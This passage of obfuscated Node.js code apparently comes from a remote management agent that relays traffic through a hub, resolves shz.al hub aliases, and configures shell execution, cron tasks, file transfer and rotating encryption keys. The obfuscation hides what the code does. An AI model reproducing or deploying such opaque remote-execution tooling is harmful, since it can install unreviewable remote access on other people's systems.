        i[n] = Array['isArray'](o) ? o[0x0] : o;
    }
    let j;
    try {
        j = new a0cS(h, { 'headers': i });
    } catch (q) {
        a[e1(0x23b)](0x3f3, String(q && q[e1(0x163)] || q)[e1(0xb3a)](0x0, 0x64));
        return;
    }
    const l = [];
    let m = ![];
    j['on'](c[e1(0x1185)], () => {
        const e2 = e1;
        m = !![];
        for (const r of l)
            j[e2(0x6a5)](r[e2(0xb72)], { 'binary': r['binary'] });
        l['length'] = 0x0;
    }), j['on'](c[e1(0x108b)], (r, s) => {
        const e3 = e1;
        if (c[e3(0x7a4)](a[e3(0x119f)], a[e3(0x888)]))
            a['send'](r, { 'binary': s });
    }), j['on'](c[e1(0x1e7)], () => {
        const e4 = e1;
        try {
            a[e4(0x23b)](0x3e8, c['qrtbV']);
        } catch (r) {
        }
    }), j['on'](c[e1(0xd7d)], () => {
        const e5 = e1;
        try {
            a[e5(0x23b)](0x3f3, c[e5(0x9d3)]);
        } catch (r) {
        }
    }), a['on'](c[e1(0x108b)], (r, s) => {
        const e6 = e1;
        if (m)
            j[e6(0x6a5)](r, { 'binary': s });
        else
            l[e6(0x685)]({
                'data': r,
                'binary': s
            });
    }), a['on'](c[e1(0x1e7)], () => {
        const e7 = e1;
        try {
            j[e7(0x23b)]();
        } catch (r) {
        }
    }), a['on'](c[e1(0xd7d)], () => {
        const e8 = e1;
        try {
            j[e8(0x23b)]();
        } catch (r) {
        }
    });
}
function a0ar(a, b) {
    const e9 = a0dc, c = new Error(b);
    return c[e9(0x775)] = a, c;
}
function a0as(a, b, c, d, f, g, h = {}) {
    const ea = a0dc, i = {
            'YDQeu': function (j, k) {
                return j(k);
            },
            'VNgsm': function (j, k, l) {
                return j(k, l);
            },
            'UDmVQ': ea(0x7ce),
            'fMLCi': ea(0xb72),
            'foUwk': ea(0x199),
            'lreyp': ea(0x384),
            'GmswU': ea(0x9e0),
            'qNXpf': function (j, k) {
                return j(k);
            },
            'tVehM': function (j, k) {
                return j === k;
            },
            'QsmcS': ea(0xdbc)
        };
    return new Promise((j, k) => {
        const ef = ea, l = {
                'Tljkc': function (t, v) {
                    const eb = a0b;
                    return i[eb(0x679)](t, v);
                },
                'jLlzL': function (t, v) {
                    const ec = a0b;
                    return i[ec(0x679)](t, v);
                },
                'KlOBj': function (t, v) {
                    return t > v;
                },
                'CbZnn': function (t, v) {
                    const ed = a0b;
                    return i[ed(0x679)](t, v);
                },
                'IyZwG': function (t, v, w) {
                    const ee = a0b;
                    return i[ee(0x470)](t, v, w);
                },
                'ijApc': i[ef(0x1021)],
                'rkAGW': ef(0x629),
                'MvYLF': i['fMLCi'],
                'QlQkx': i['foUwk'],
                'SwTvF': i[ef(0x93)],
                'sRuDs': i[ef(0xb42)]
            };
        let m;
        try {
            m = new URL(b);
        } catch (t) {
            return i[ef(0xd8a)](k, t);
        }
        const n = i[ef(0xcbf)](m[ef(0x7e4)], i[ef(0xe2e)]) ? a0h : a0g;
        let o = ![], p = null;
        const q = v => {
                const eg = ef;
                if (o)
                    return;
                o = !![];
                if (p)
                    l[eg(0x86c)](clearTimeout, p);
                l[eg(0x100d)](j, v);
            }, r = v => {
                if (o)
                    return;
                o = !![];
                if (p)
                    i['YDQeu'](clearTimeout, p);
                k(v);
            }, s = n[ef(0x5c7)](m, {
                'method': a,
                'headers': c
            }, v => {
                const ej = ef, w = {
                        'rnPyO': function (A, B) {
                            const eh = a0b;
                            return l[eh(0x2ff)](A, B);
                        },
                        'ReYqH': function (A, B) {
                            return l['CbZnn'](A, B);
                        },
                        'xgkUS': function (A, B, C) {
                            const ei = a0b;
                            return l[ei(0x709)](A, B, C);
                        },
                        'QRbBP': l['ijApc'],
                        'JXimP': l['rkAGW']
                    }, x = [];
                let y = 0x0, z = ![];
                v['on'](l[ej(0xd3b)], A => {
                    const ek = ej;
                    if (z || o)
                        return;
                    y += A[ek(0x77b)];
                    if (w['rnPyO'](y, g)) {
                        z = !![], w[ek(0xb71)](r, h['tooLargeError'] || w[ek(0x1e3)](a0ar, w[ek(0x87d)], w[ek(0x6a4)])), v[ek(0x1df)]();
                        return;
                    }
                    x[ek(0x685)](A);
                }), v['on'](l[ej(0xbb5)], () => {
                    const el = ej;
                    if (z || o)
                        return;
                    w[el(0xb71)](q, {
                        'status': v['statusCode'],
                        'headers': v['headers'],
                        'body': Buffer['concat'](x)
                    });
                }), v['on'](l[ej(0x9b6)], r);
            });
        if (h[ef(0xc9)]) {
            p = i[ef(0x470)](setTimeout, () => {
                const em = ef;
                r(h[em(0xcbd)] || new Error(l['sRuDs'])), s[em(0x1df)]();
            }, h[ef(0xc9)]);
            if (p['unref'])
                p[ef(0x81a)]();
        }
        s[ef(0x96f)](f, () => {
            const en = ef;
            l[en(0x86c)](r, h[en(0xcbd)] || new Error(l[en(0x641)])), s[en(0x1df)]();
        }), s['on'](i[ef(0x93)], r);
        if (d && d['length'])
            s[ef(0x438)](d);
        s[ef(0x199)]();
    });
}
function a0at(a) {
    const eo = a0dc, b = {
            'bRyWh': function (d, f) {
                return d(f);
            },
            'qDmDN': eo(0xceb)
        }, c = {};
    for (const [d, f] of Object[eo(0x82e)](a || {})) {
        const g = b[eo(0x833)](String, d)[eo(0x9f4)]();
        if (a0a6['has'](g) || g === b['qDmDN'] || g[eo(0x1071)](eo(0xae7)))
            continue;
        c[d] = f;
    }
    return c;
}
function a0au(a) {
    const ep = a0dc, b = {
            'lfjmk': function (n, o, p) {
                return n(o, p);
            },
            'XETtj': function (n, o) {
                return n > o;
            },
            'rTKqe': ep(0x7ce),
            'CnJYf': function (n, o) {
                return n(o);
            },
            'wLGyN': ep(0xcde),
            'OwvZR': function (n, o) {
                return n === o;
            },
            'NdjkE': ep(0x810)
        }, {
            port: c,
            whitelist: d,
            path: f,
            query: g,
            headers: h,
            body: i,
            maxBody: j
        } = a;
    if (d && !d[ep(0xc15)](c))
        throw b[ep(0x925)](a0ar, 'port_not_allowed', ep(0xdb8)[ep(0x10da)](c, ep(0xfe7)));
    if (i && b[ep(0x84)](i[ep(0x77b)], j))
        throw a0ar(b[ep(0x1056)], ep(0xbbe)['concat'](j, '\x20字节)'));
    const k = ep(0xf6c)[ep(0x10da)](c)['concat'](f)[ep(0x10da)](g ? '?' + g : ''), l = b[ep(0xb05)](a0ae, h);
    if (a['forwardedFor'])
        l[b[ep(0x8dc)]] = a['forwardedFor'];
    const m = Buffer[ep(0x4ae)](i) ? i[ep(0x77b)] : b[ep(0xd40)](typeof i, b['NdjkE']) ? Buffer[ep(0xcc5)](i) : 0x0;
    return l[ep(0xceb)] = b[ep(0xb05)](String, m), {
        'url': k,
        'headers': l
    };
}
function a0av(a, b, c, d, f) {
    const eq = a0dc, g = {
            'NjwaC': function (h, i) {
                return h(i);
            },
            'HBBpj': function (h, i) {
                return h(i);
            },
            'KpCUu': function (h, i) {
                return h === i;
            },
            'iildm': eq(0xdbc),
            'qwlCH': eq(0x384)
        };
    return new Promise((h, i) => {
        const es = eq, j = {
                'szJST': function (n, o) {
                    const er = a0b;
                    return g[er(0xdb1)](n, o);
                }
            };
        let k;
        try {
            k = new URL(b);
        } catch (n) {
            return g[es(0xa23)](i, n);
        }
        const l = g[es(0x373)](k['protocol'], g[es(0x878)]) ? a0h : a0g, m = l[es(0x5c7)](k, {
                'method': a,
                'headers': c
            }, o => {
                const et = es;
                j[et(0x23c)](h, {
                    'status': o[et(0x52a)],
                    'headers': o['headers'],
                    'res': o
                });
            });
        m[es(0x96f)](f, () => m[es(0x1df)](new Error('loopback\x20request\x20timeout'))), m['on'](g[es(0xd19)], i);
        if (d && d[es(0x77b)])
            m[es(0x438)](d);
        m[es(0x199)]();
    });
}
async function a0aw(a) {
    const eu = a0dc, b = {
            'MKPrI': function (n, o, p, q, r, s, t) {
                return n(o, p, q, r, s, t);
            },
            'YvBba': function (n, o) {
                return n(o);
            }
        }, {
            url: c,
            headers: d
        } = a0au(a), {
            port: f,
            maxBody: g,
            relayTimeout: h,
            method: i,
            body: j
        } = a;
    let k, l, m;
    try {
        a[eu(0x7a7)] ? {
            status: k,
            headers: l,
            body: m
        } = await a[eu(0x7a7)](i, c, d, j) : {
            status: k,
            headers: l,
            body: m
        } = await b[eu(0x84e)](a0as, i, c, d, j, h, g);
    } catch (n) {
        if (n && n['relayCode'])
            throw n;
        throw a0ar('loopback_unreachable', b['YvBba'](String, n && n['message'] || n)[eu(0xb3a)](0x0, 0x12c));
    }
    if (m[eu(0x77b)] > g)
        throw a0ar(eu(0x7ce), eu(0x116f)[eu(0x10da)](g, eu(0xa6d)));
    return {
        'status': k,
        'headers': l,
        'body': m
    };
}
function a0ax(a) {
    const ev = a0dc, b = {
            'bwJzY': function (f, g) {
                return f(g);
            },
            'jnzrp': ev(0x78f),
            'KXMSP': function (f, g) {
                return f + g;
            }
        }, c = b[ev(0x70c)](String, a || '')[ev(0xa4d)](), d = c['indexOf'](b['jnzrp']);
    return d < 0x0 ? '' : c['slice'](b['KXMSP'](d, 0x3))['split']('/')[0x0];
}
function a0ay(a) {
    const ew = a0dc, b = {
            'scXWJ': function (m, n) {
                return m(n);
            },
            'zJFqE': function (m, n) {
                return m + n;
            },
            'yycPG': function (m, n) {
                return m !== n;
            },
            'QKDGr': 'shz.al'
        }, c = b[ew(0x8ca)](String, a || '')['trim'](), d = c[ew(0xe3b)](/[\t\r\n]/g, ''), f = d[ew(0x10d3)](/^[A-Za-z][A-Za-z0-9+.-]*:([\s\S]*)$/);
    if (!f)
        return ![];
    let g = f[0x1];
    if (g[ew(0x1071)]('//'))
        g = g[ew(0xb3a)](0x2);
    const h = g['match'](/^([^/?#\\]*)([\s\S]*)$/);
    if (!h)
        return ![];
    const i = h[0x1], j = h[0x2], k = i[ew(0xb3a)](b[ew(0x454)](i[ew(0x1a6)]('@'), 0x1)), l = k['split'](':', 0x1)[0x0]['trim']()[ew(0x9f4)]();
    if (b[ew(0xeae)](l, b['QKDGr']))
        return ![];
    return j['startsWith']('/~') || j['includes']('\x5c') && g[ew(0xc15)]('/~');
}
function a0az(a) {
    const ex = a0dc, b = {
            'gPXjU': function (d, f) {
                return d(f);
            },
            'ffePO': function (d, f) {
                return d || f;
            }
        }, c = b['gPXjU'](String, b[ex(0x107f)](a, ''))['trim']();
    return a0ay(c) ? c : c[ex(0xe3b)](/\/+$/, '');
}
function a0aA(a) {
    const ey = a0dc, b = {
            'BrwGv': function (j, k) {
                return j(k);
            },
            'VTDPb': function (j, k) {
                return j(k);
            },
            'ceDpz': function (j, k) {
                return j || k;
            },
            'ARwRH': ey(0x1040),
            'PLOex': 'shz.al\x20Hub\x20别名非法',
            'wOuxH': ey(0xdfd),
            'AuGZc': ey(0x401),
            'KMvTf': ey(0x900),
            'EFTAp': function (j, k) {
                return j > k;
            },
            'NyVbn': function (j, k) {
                return j !== k;
            },
            'npUKI': function (j, k) {
                return j(k);
            },
            'gWICB': function (j, k) {
                return j < k;
            },
            'vYaBH': ey(0x3e1)
        };
    if (!b['BrwGv'](a0ay, a))
        return null;
    const c = b['VTDPb'](String, b[ey(0x422)](a, ''))[ey(0xa4d)]();
    if (c[ey(0xc15)]('\x5c'))
        return ey(0x6fa);
    if (/[\s\u0000-\u001f\u007f-\u009f]/[ey(0x367)](c))
        return 'shz.al\x20Hub\x20别名含空白或控制字符';
    if (c[ey(0xc15)]('?') || c[ey(0xc15)]('#'))
        return b[ey(0x10c7)];
    const d = c['match'](/^([A-Za-z][A-Za-z0-9+.-]*):\/\/([^/?#]+)(\/[^?#]*)$/);
    if (!d)
        return b[ey(0xef0)];
    const f = d[0x1]['toLowerCase'](), g = d[0x2], h = d[0x3];
    if (f !== b[ey(0x374)])
        return b[ey(0xd04)];
    if (g[ey(0xc15)]('@'))
        return ey(0xda4);
    if (g['includes'](':')) {
        const j = g['indexOf'](':'), k = g[ey(0xb3a)](0x0, j)[ey(0x9f4)](), l = g[ey(0xb3a)](j + 0x1);
        if (k !== b['KMvTf'] || !/^[0-9]+$/['test'](l))
            return b[ey(0xef0)];
        if (b[ey(0x4f4)](l[ey(0x77b)], 0x5) || b[ey(0xe53)](b[ey(0xb9d)](Number, l), 0x1bb))
            return ey(0x5d7);
    } else {
        if (b['NyVbn'](g[ey(0x9f4)](), b[ey(0x1137)]))
            return b[ey(0xef0)];
    }
    if (!h['startsWith']('/~'))
        return b[ey(0xef0)];
    const i = h[ey(0xb3a)](0x2);
    if (b['gWICB'](i[ey(0x77b)], 0x3))
        return b['vYaBH'];
    if (!/^[A-Za-z0-9+_\-*$=@,;/\[\]]+$/['test'](i))
        return ey(0xe17);
    return null;
}
function a0aB(a) {
    const ez = a0dc, b = {
            'EtTSS': function (h, i) {
                return h(i);
            },
            'VldFZ': function (h, i) {
                return h == i;
            },
            'qTULR': ez(0x311),
            'TaRSa': function (h, i) {
                return h > i;
            },
            'bRMVj': ez(0x220),
            'yhChE': ez(0x117c),
            'VyChs': ez(0xb4a),
            'FGjqQ': 'shz.al\x20响应中的\x20Hub\x20地址非法',
            'zIUUL': function (h, i) {
                return h !== i;
            },
            'GGeVz': 'http:',
            'ssZGX': function (h, i) {
                return h !== i;
            },
            'GAjYi': ez(0xdbc),
            'ZCVJY': 'shz.al\x20响应中的\x20Hub\x20地址缺少合法\x20scheme\x20或\x20host',
            'xmNpL': ez(0x487),
            'mJJnh': function (h, i) {
                return h < i;
            },
            'yBDql': function (h, i) {
                return h(i);
            },
            'qvaRn': ez(0x104f),
            'leYep': function (h, i) {
                return h < i;
            },
            'EUxHU': ez(0x64a)
        }, c = b[ez(0x5b9)](String, b[ez(0x4a2)](a, null) ? '' : a)[ez(0xa4d)]();
    if (!c)
        throw new Error(b[ez(0x482)]);
    if (b[ez(0x107b)](c['length'], 0x200))
        throw new Error('shz.al\x20响应中的\x20Hub\x20地址超过\x20512\x20字符');
    if (!/^https?:\/\//['test'](c))
        throw new Error(b[ez(0xcbc)]);
    if (c[ez(0xc15)]('\x5c') || /[\s\u0000-\u001f\u007f-\u009f]/[ez(0x367)](c))
        throw new Error(b[ez(0x13d)]);
    if (c[ez(0xc15)]('?') || c[ez(0xc15)]('#'))
        throw new Error(b['VyChs']);
    let d;
    try {
        d = new URL(c);
    } catch (h) {
        throw new Error(b[ez(0xcd5)]);
    }
    if (b[ez(0x7ed)](d[ez(0x7e4)], b['GGeVz']) && b[ez(0x5e0)](d[ez(0x7e4)], b['GAjYi']))
        throw new Error(b[ez(0x670)]);
    const f = b['EtTSS'](a0ax, c);
    if (f[ez(0xc15)]('@'))
        throw new Error(b[ez(0x2ed)]);
    if (f['endsWith'](':'))
        throw new Error(ez(0xd73));
    if (d[ez(0xcec)] && (b[ez(0xb2f)](Number(d[ez(0xcec)]), 0x1) || b[ez(0x107b)](b[ez(0xfbb)](Number, d[ez(0xcec)]), 0xffff)))
        throw new Error(b[ez(0x5d8)]);
    let g;
    if (f['startsWith']('[')) {
        const i = f['indexOf'](']');
        g = b['leYep'](i, 0x0) ? '' : f['slice'](0x1, i);
        if (a0i[ez(0xe8b)](g) !== 0x6)
            throw new Error(b['EUxHU']);
    } else {
        g = f[ez(0x136)](':', 0x1)[0x0];
        if (!a0i[ez(0xe8b)](g) && (g['length'] > 0xfd || !g['split']('.')[ez(0xe39)](j => /^[A-Za-z0-9](?:[A-Za-z0-9-]{0,61}[A-Za-z0-9])?$/['test'](j))))
            throw new Error(b['EUxHU']);
    }
    return c[ez(0xe3b)](/\/+$/, '');
}
function a0aC(a) {
    const eA = a0dc, b = {
            'CGoXE': function (g, h) {
                return g(h);
            },
            'KUwsw': function (g, h) {
                return g(h);
            },
            'qXPxu': function (g, h) {
                return g(h);
            },
            'qOdpL': 'content-type',
            'yOusw': 'shz.al\x20别名响应不是\x20text/plain',
            'VeXDe': function (g, h) {
                return g !== h;
            },
            'FfpFE': 'identity',
            'FyAUO': eA(0x32a)
        }, c = {};
    for (const [g, h] of Object[eA(0x82e)](a || {}))
        c[b[eA(0x4f2)](String, g)[eA(0x9f4)]()] = b[eA(0xdeb)](String, h);
    const d = b['qXPxu'](String, c[b[eA(0xcbb)]] || '')['split'](';', 0x1)[0x0][eA(0xa4d)]()[eA(0x9f4)](), f = String(c[eA(0x204)] || '')[eA(0xa4d)]()[eA(0x9f4)]();
    if (d !== 'text/plain')
        throw new Error(b[eA(0xa6a)]);
    if (f && b[eA(0x6c4)](f, b['FfpFE']))
        throw new Error(b[eA(0x2ef)]);
}
async function a0aD(a, b = null) {
    const eB = a0dc, c = {
            'wJART': function (j, k) {
                return j(k);
            },
            'mFOWn': 'text/plain',
            'iolyo': function (j, k, l, m, n) {
                return j(k, l, m, n);
            },
            'FCyQW': function (j, k, l, m, n, o, p, q) {
                return j(k, l, m, n, o, p, q);
            },
            'YNwkp': 'GET',
            'DObYx': '请求超过\x2015s\x20总超时',
            'WYRIN': function (j, k) {
                return j + k;
            },
            'YQUUf': eB(0xbd3),
            'yBdET': function (j, k) {
                return j !== k;
            },
            'LGeMO': function (j, k) {
                return j > k;
            },
            'jcBYI': eB(0x179),
            'uwZHj': eB(0x671)
        }, d = c[eB(0xe83)](a0aA, a);
    if (d)
        throw new Error(d);
    const f = {
        'Accept': c[eB(0xb7f)],
        'User-Agent': 'curl/8.5.0',
        'Accept-Encoding': 'identity'
    };
    let g;
    try {
        g = b ? await c[eB(0x57c)](b, 'GET', a, f, null) : await c[eB(0x4f3)](a0as, c[eB(0xfd4)], a, f, null, 0x3a98, 0x1000, {
            'totalTimeoutMs': 0x3a98,
            'timeoutError': new Error(c[eB(0x2e4)]),
            'tooLargeError': new Error(eB(0x99b))
        });
    } catch (j) {
        throw new Error(c[eB(0xe7c)](c[eB(0x3e5)], c[eB(0xe83)](String, j && j[eB(0x163)] || j)[eB(0xb3a)](0x0, 0xc8)));
    }
    if (c[eB(0xcf9)](g['status'], 0xc8))
        throw new Error('shz.al\x20别名解析失败:\x20HTTP\x20'[eB(0x10da)](g[eB(0xe84)]));
    c['wJART'](a0aC, g[eB(0x8d)]);
    const h = Buffer[eB(0x877)](g['body'] || '');
    if (c[eB(0x1ad)](h[eB(0x77b)], 0x1000))
        throw new Error(c['jcBYI']);
    let i;
    try {
        i = new TextDecoder(eB(0x700), { 'fatal': !![] })['decode'](h);
    } catch (k) {
        throw new Error(c[eB(0x889)]);
    }
    return a0aB(i);
}
function a0aE(a, c, d) {
    const eC = a0dc, g = {
            'whFOK': function (k, l) {
                return k || l;
            }
        }, h = Math[eC(0xab7)](0.5, g[eC(0x212)](c, 0x2)), i = Math['max'](h, g['whFOK'](d, 0x3c)), j = Math['max'](0x0, a - 0x1);
    return Math[eC(0x640)](h * Math[eC(0x74e)](0x2, j), i);
}
function a0aF() {
    const eD = a0dc;
    return new Date()[eD(0x82f)]()[eD(0xe3b)](/\.\d{3}Z$/, 'Z');
}
class a0aG extends Error {
    constructor(a, b) {
        const eE = a0dc, c = { 'PMEwX': eE(0xdc3) };
        super('['[eE(0x10da)](a, ']\x20')['concat'](b)), this[eE(0xb27)] = c[eE(0xde5)], this[eE(0x975)] = a;
    }
}
class a0aH {
    static ['Rtimeout'] = parseInt(process.env.EXEC_TIMEOUT || '30');
    static [a0dc(0x118f)] = (process.env.EXEC_SHELL || a0dc(0x4de))[a0dc(0x9f4)]() === 'true';
    static ['DEBUG'] = (process.env.DEBUG || a0dc(0xdff))[a0dc(0x9f4)]() === 'true';
    static [a0dc(0xaf8)] = parseInt(process.env.TIMESTAMP_WINDOW || a0dc(0x1d4));
    static [a0dc(0x306)] = parseInt(process.env.LOG_LEVEL || (this[a0dc(0xe12)] ? '0' : '3'), 0xa);
    static [a0dc(0x817)] = a0aH[a0dc(0x848)](a0dc(0x737), a0dc(0x1094)) || 'ECDSA公钥内容';
    static [a0dc(0x1af)] = a0aH[a0dc(0x848)](a0dc(0x739), a0dc(0x788)) || 'ECIES公钥内容';
    static [a0dc(0x287)] = parseInt(process.env.TEMPKEY_TTL || a0dc(0x141), 0xa);
    static ['TEMPKEY_MAX_TTL_HOURS'] = parseInt(process.env.TEMPKEY_MAX_TTL || a0dc(0x141), 0xa);
    static [a0dc(0x5c0)] = a0U();
    static [a0dc(0x575)] = parseInt(process.env.MAX_UPLOAD_SIZE || a0dc(0x347));
    static [a0dc(0x5d2)] = (process.env.FOLLOW_SYMLINKS || a0dc(0xdff))[a0dc(0x9f4)]() === a0dc(0x4de);
    static [a0dc(0xbea)] = Number['isFinite'](parseInt(process.env.DOWNLOAD_ENCRYPT_MAX || '4194304', 0xa)) ? parseInt(process.env.DOWNLOAD_ENCRYPT_MAX || '4194304', 0xa) : 0x400000;
    static [a0dc(0x33e)] = (process.env.FILE_AUDIT_LOG || a0dc(0x4de))[a0dc(0x9f4)]() === 'true';
    static [a0dc(0xda)] = [];
    static [a0dc(0x708)] = {};
    static [a0dc(0xb01)] = ![];
    static [a0dc(0xd1e)] = parseInt(process.env.TASK_TIMEOUT || a0dc(0xa50));
    static [a0dc(0x75d)] = parseInt(process.env.CRON_INTERVAL || '30');
    static [a0dc(0x16c)] = [];
    static ['crontasks_log'] = [];
    static [a0dc(0x938)] = parseInt(process.env.MAX_TASK_LOG || a0dc(0xd4c));
    static [a0dc(0x106f)] = process.env.HOST || a0dc(0xc30);
    static ['PORT'] = parseInt(process.env.KPORT || process.env.PORT || process.env.SERVER_PORT || a0dc(0xcb0));
    static [a0dc(0x4d9)] = ((() => {
        const eF = a0dc, a = {
                'vmLBU': function (c, d) {
                    return c || d;
                }
            }, b = (process.env.KMODE || '0')['trim']();
        return /^[12]q(?:uic)?$/i['test'](b) ? b[0x0] : a[eF(0x1034)](b, '0');
    })());
    static [a0dc(0xdc7)] = /^[12]q(?:uic)?$/i[a0dc(0x367)]((process.env.KMODE || '')[a0dc(0xa4d)]());
    static [a0dc(0xfd5)] = (process.env.KNAME || '')[a0dc(0xa4d)]();
    static ['KNAME_KEY'] = (process.env.KNAME_KEY || '')[a0dc(0xa4d)]();
    static [a0dc(0xd57)] = process.env.KPATH || '';
    static [a0dc(0x205)] = a0az(process.env.KHUB || '');
    static [a0dc(0x920)] = (process.env.KHUB_PUBLIC_URL || '')['trim']()[a0dc(0xe3b)](/\/+$/, '');
    static ['KHUB_GROUP'] = (process.env.KHUB_GROUP || '')['trim']()[a0dc(0x9f4)]();
    static ['KHUB_PORTS'] = a0a7(process.env.KHUB_PORTS || '');
    static [a0dc(0xc37)] = a0a7(process.env.KPROXY_PORTS || '');
    static ['KISAMA_HUB_RETRY_BASE_SECONDS'] = parseFloat(process.env.KISAMA_HUB_RETRY_BASE_SECONDS || '2') || 0x2;
    static [a0dc(0xaf)] = parseFloat(process.env.KISAMA_HUB_RETRY_MAX_SECONDS || '60') || 0x3c;
    static [a0dc(0x261)] = parseFloat(process.env.KISAMA_HUB_PING_INTERVAL || '20') || 0x14;
    static [a0dc(0x148)] = parseFloat(process.env.KISAMA_HUB_RELAY_TIMEOUT || '60') || 0x3c;
    static [a0dc(0x1097)] = parseInt(process.env.KISAMA_HUB_MAX_BODY || String(0x40 * 0x400 * 0x400), 0xa) || 0x40 * 0x400 * 0x400;
    static [a0dc(0xf7c)] = (process.env.KISAMA_DNS || a0dc(0x903))[a0dc(0xa4d)]()[a0dc(0x9f4)]();
    static [a0dc(0x92e)] = (process.env.KISAMA_DOH_SERVERS || '')[a0dc(0xa4d)]();
    static [a0dc(0xcc9)] = [
        a0dc(0xe6a),
        'https://1.1.1.1/dns-query',
        a0dc(0xd46)
    ];
    static [a0dc(0x78a)] = process.env.AGENT_VERSION || a0dc(0xe93);
    static [a0dc(0xd86)] = a0k['randomBytes'](0x20)[a0dc(0x1165)]('base64');
    static ['NOISE_KEYS_INTERNAL'] = a0a3[a0dc(0x5f5)]();
    static [a0dc(0xa02)]() {
        const eG = a0dc, a = { 'gzkeL': eG(0xc23) };
        return a0k[eG(0xbc3)](eG(0xd5d), Buffer['from'](this[eG(0xd86)], a[eG(0xd53)]))[eG(0xb10)](eG(0x8f8))['digest'](a[eG(0xd53)]);
    }
    static ['rotateOperationalSecrets']() {
        const eH = a0dc, a = { 'iXusB': eH(0xc23) }, b = a0a3['generatePair']();
        this['NOISE_KEYS_INTERNAL']['control'] = b[eH(0xb95)], this['NOISE_KEY'][eH(0x127)][eH(0x91c)] = b[eH(0xb95)][eH(0x64c)], this['SESSION_KEY'] = a0k[eH(0x28f)](0x20)[eH(0x1165)](a['iXusB']), this['_status_cache'] = null, this[eH(0x112d)] = 0x0, a0S[eH(0xd20)]('🔄\x20[SECURITY]\x20临时密钥过期,\x20已轮换\x20SESSION_KEY\x20与控制端\x20Noise\x20密钥对\x20(合法控制端需重新认证获取\x20baseinfo\x20新密钥)');
    }
    static [a0dc(0x545)] = {
        'controller': { 'private': this[a0dc(0xdc0)][a0dc(0xb95)]['private_b64'] },
        'agent': { 'public': this[a0dc(0xdc0)][a0dc(0xbbf)][a0dc(0x4a3)] }
    };
    static [a0dc(0x493)] = 0xe10;
    static [a0dc(0x1057)] = 0x1e;
    static [a0dc(0x42e)] = 0x3c;
    static [a0dc(0x90a)] = 0x1e;
    static [a0dc(0xf96)] = null;
    static [a0dc(0x935)] = null;
    static [a0dc(0x7fd)] = null;
    static [a0dc(0x3ee)] = 0x0;
    static [a0dc(0xcae)] = 0x0;
    static [a0dc(0x164)] = null;
    static [a0dc(0xd2b)] = null;
    static [a0dc(0x4e6)] = 0x0;
    static ['_baseinfo_net_fail_time'] = 0x0;
    static [a0dc(0xe20)] = null;
    static [a0dc(0x90b)] = null;
    static ['_status_cache_time'] = 0x0;
    static [a0dc(0xd6c)] = null;
    static ['_baseInfoNowMs']() {
        const eI = a0dc, a = {
                'TGPRy': function (b, c) {
                    return b(c);
                },
                'EPxhm': function (b, c) {
                    return b / c;
                }
            };
        return a[eI(0x88)](Number, a[eI(0x1da)](process[eI(0xeaf)][eI(0x917)](), 0xf4240n));
    }
    static [a0dc(0xaff)](a) {
        return a ? { ...a } : null;
    }
    static async ['getBaseInfoP']() {
        const eJ = a0dc;
        if (this[eJ(0xf96)])
            return this[eJ(0xaff)](this[eJ(0xf96)]);
        return !this[eJ(0x935)] && (this[eJ(0x935)] = new a0aS()[eJ(0xd39)]()['catch'](a => {
            const eK = eJ;
            return a0S[eK(0x16d)]('BaseInfo\x20P\x20级探测失败,\x20使用兜底值且不再重试:\x20'[eK(0x10da)](a['message']), 0x1), a0aS[eK(0xcb6)]();
        })[eJ(0x4ca)](a => {
            const eL = eJ;
            return this[eL(0xf96)] = a, a;
        })[eJ(0x7e)](() => {
            const eM = eJ;
            this[eM(0x935)] = null;
        })), this['_cloneBaseInfoPart'](await this[eJ(0x935)]);
    }
    static async ['getBaseInfoLocal'](a) {
        const eN = a0dc, b = {
                'ZQIsu': function (d, f) {
                    return d - f;
                },
                'JRUvB': function (d, f) {
                    return d * f;
                },
                'IHeTZ': function (d, f) {
                    return d < f;
                },
                'uHUSv': function (d, f) {
                    return d * f;
                }
            }, c = this[eN(0x7b2)]();
        if (this[eN(0x7fd)] && b[eN(0x1145)](c, this[eN(0x3ee)]) < b['JRUvB'](this[eN(0x1057)], 0x3e8))
            return this['_cloneBaseInfoPart'](this['_baseinfo_local_cache']);
        if (this[eN(0xcae)] && b[eN(0x7b0)](c - this[eN(0xcae)], b[eN(0xa5d)](this[eN(0x42e)], 0x3e8)))
            return this['_cloneBaseInfoPart'](this[eN(0x7fd)] || a0aS['localFallback']());
        return !this['_baseinfo_local_promise'] && (this[eN(0x164)] = new a0aS()[eN(0xce6)](a)[eN(0x4ca)](d => {
            const eO = eN;
            return this[eO(0x7fd)] = d, this[eO(0x3ee)] = this['_baseInfoNowMs'](), this[eO(0xcae)] = 0x0, d;
        })[eN(0x3e6)](d => {
            const eP = eN;
            return a0S[eP(0x16d)](eP(0x1194)[eP(0x10da)](d[eP(0x163)]), 0x1), this['_baseinfo_local_fail_time'] = this[eP(0x7b2)](), this[eP(0x7fd)] || a0aS['localFallback']();
        })['finally'](() => {
            this['_baseinfo_local_promise'] = null;
        })), this[eN(0xaff)](await this[eN(0x164)]);
    }
    static async [a0dc(0xaea)]() {
        const eQ = a0dc, a = {
                'ktwPr': function (c, d) {
                    return c < d;
                },
                'QkkEH': function (c, d) {
                    return c - d;
                },
                'KOLnp': function (c, d) {
                    return c * d;
                },
                'rFRgc': function (c, d) {
                    return c - d;
                }
            }, b = this[eQ(0x7b2)]();
        if (this['_baseinfo_net_cache'] && a[eQ(0x531)](a[eQ(0xae)](b, this[eQ(0x4e6)]), a[eQ(0x9cf)](this[eQ(0x493)], 0x3e8)))
            return this[eQ(0xaff)](this[eQ(0xd2b)]);
        if (this[eQ(0x9c8)] && a['rFRgc'](b, this[eQ(0x9c8)]) < a['KOLnp'](this['BASEINFO_FAIL_BACKOFF'], 0x3e8))
            return this[eQ(0xaff)](this['_baseinfo_net_cache'] || a0aS[eQ(0x578)]());
        return !this[eQ(0xe20)] && (this[eQ(0xe20)] = new a0aS()[eQ(0xd8c)]()[eQ(0x4ca)](c => {
            const eR = eQ;
            return this['_baseinfo_net_cache'] = c, this['_baseinfo_net_time'] = this[eR(0x7b2)](), this[eR(0x9c8)] = 0x0, c;
        })[eQ(0x3e6)](c => {
            const eS = eQ;
            return a0S[eS(0x16d)](eS(0x280)[eS(0x10da)](c[eS(0x163)]), 0x1), this[eS(0x9c8)] = this['_baseInfoNowMs'](), this[eS(0xd2b)] || a0aS['netFallback']();
        })['finally'](() => {
            const eT = eQ;
            this[eT(0xe20)] = null;
        })), this['_cloneBaseInfoPart'](await this[eQ(0xe20)]);
    }
    static [a0dc(0x848)](a, b) {
        const eU = a0dc, c = { 'fwQFZ': 'utf8' }, d = process.env[a];
        if (d)
            return d;
        const f = a0o[eU(0x801)](__dirname, b);
